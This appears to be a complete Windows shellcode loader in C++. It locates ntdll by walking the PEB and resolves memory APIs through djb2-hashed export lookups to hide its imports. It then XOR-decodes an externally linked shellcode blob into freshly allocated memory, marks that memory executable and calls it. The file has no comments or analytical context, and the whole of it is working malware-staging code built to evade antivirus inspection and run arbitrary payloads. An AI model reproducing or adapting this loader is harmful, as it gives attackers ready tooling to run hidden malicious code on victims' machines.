#include <windows.h>

typedef NTSTATUS (NTAPI *pNtAllocateVirtualMemory)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *pNtFreeVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG);

extern "C" unsigned char shellcode_blob[];
extern "C" unsigned int  shellcode_size;
extern "C" unsigned char shellcode_key;

#ifdef _M_IX86
#define PEB_OFFSET 0x30
#define READ_TEB(off) __readfsdword(off)
#else
#define PEB_OFFSET 0x60
#define READ_TEB(off) __readgsqword(off)
#endif

struct _UNICODE_STR {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
};

struct _LDR_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    _UNICODE_STR FullDllName;
    _UNICODE_STR BaseDllName;
};

static unsigned long djb2w(wchar_t* str)
{
    unsigned long hash = 5381;
    int c;
    while ((c = *str++)) {
        if (c >= L'A' && c <= L'Z')
            c += 0x20;
        hash = ((hash << 5) + hash) + c;
    }
    return hash;
}

static unsigned long djb2a(unsigned char* str)
{
    unsigned long hash = 5381;
    int c;
    while ((c = *str++)) {
        if (c >= 'A' && c <= 'Z')
            c += 0x20;
        hash = ((hash << 5) + hash) + c;
    }
    return hash;
}

static void* get_module(unsigned long hash)
{
    PEB* peb = (PEB*)READ_TEB(PEB_OFFSET);
    PEB_LDR_DATA* ldr = peb->Ldr;
    LIST_ENTRY* head = &ldr->InMemoryOrderModuleList;
    for (LIST_ENTRY* e = head->Flink; e != head; e = e->Flink) {
        _LDR_ENTRY* entry = (_LDR_ENTRY*)((BYTE*)e - sizeof(LIST_ENTRY));
        if (djb2w(entry->BaseDllName.Buffer) == hash)
            return entry->DllBase;
    }
    return 0;
}

static void* get_func(void* mod, unsigned long hash)
{
    if (!mod) return 0;
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)mod;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)mod + dos->e_lfanew);
    PIMAGE_DATA_DIRECTORY dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir->VirtualAddress) return 0;
    PIMAGE_EXPORT_DIRECTORY exp = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)mod + dir->VirtualAddress);
    DWORD* names = (DWORD*)((BYTE*)mod + exp->AddressOfNames);
    WORD*  ords  = (WORD*) ((BYTE*)mod + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)((BYTE*)mod + exp->AddressOfFunctions);
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        if (djb2a((unsigned char*)((BYTE*)mod + names[i])) == hash)
            return (void*)((BYTE*)mod + funcs[ords[i]]);
    }
    return 0;
}

#define HASH_NTDLL       0x22d3b5ed
#define HASH_NTALLOCVM   0xc66d2fcc
#define HASH_NTPROTECTVM 0x191ec748
#define HASH_NTFREEVM    0xf429f469

int WINAPI WinMain(HINSTANCE h, HINSTANCE p, LPSTR cmd, int show)
{
    void* ntdll = get_module(HASH_NTDLL);
    if (!ntdll) return 1;

    pNtAllocateVirtualMemory fnAlloc   = (pNtAllocateVirtualMemory)get_func(ntdll, HASH_NTALLOCVM);
    pNtProtectVirtualMemory  fnProtect = (pNtProtectVirtualMemory) get_func(ntdll, HASH_NTPROTECTVM);

    if (!fnAlloc || !fnProtect) return 1;

    SIZE_T sz = (SIZE_T)shellcode_size;
    PVOID base = 0;
    NTSTATUS status = fnAlloc((HANDLE)-1, &base, 0, &sz, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (status < 0 || !base) return 1;

    unsigned char* dst = (unsigned char*)base;
    for (unsigned int i = 0; i < shellcode_size; i++)
        dst[i] = shellcode_blob[i] ^ shellcode_key;

    ULONG old = 0;
    PVOID pAddr = base;
    SIZE_T pSz = sz;
    status = fnProtect((HANDLE)-1, &pAddr, &pSz, PAGE_EXECUTE_READ, &old);
    if (status < 0) return 1;

    ((void(*)())base)();
    return 0;
}
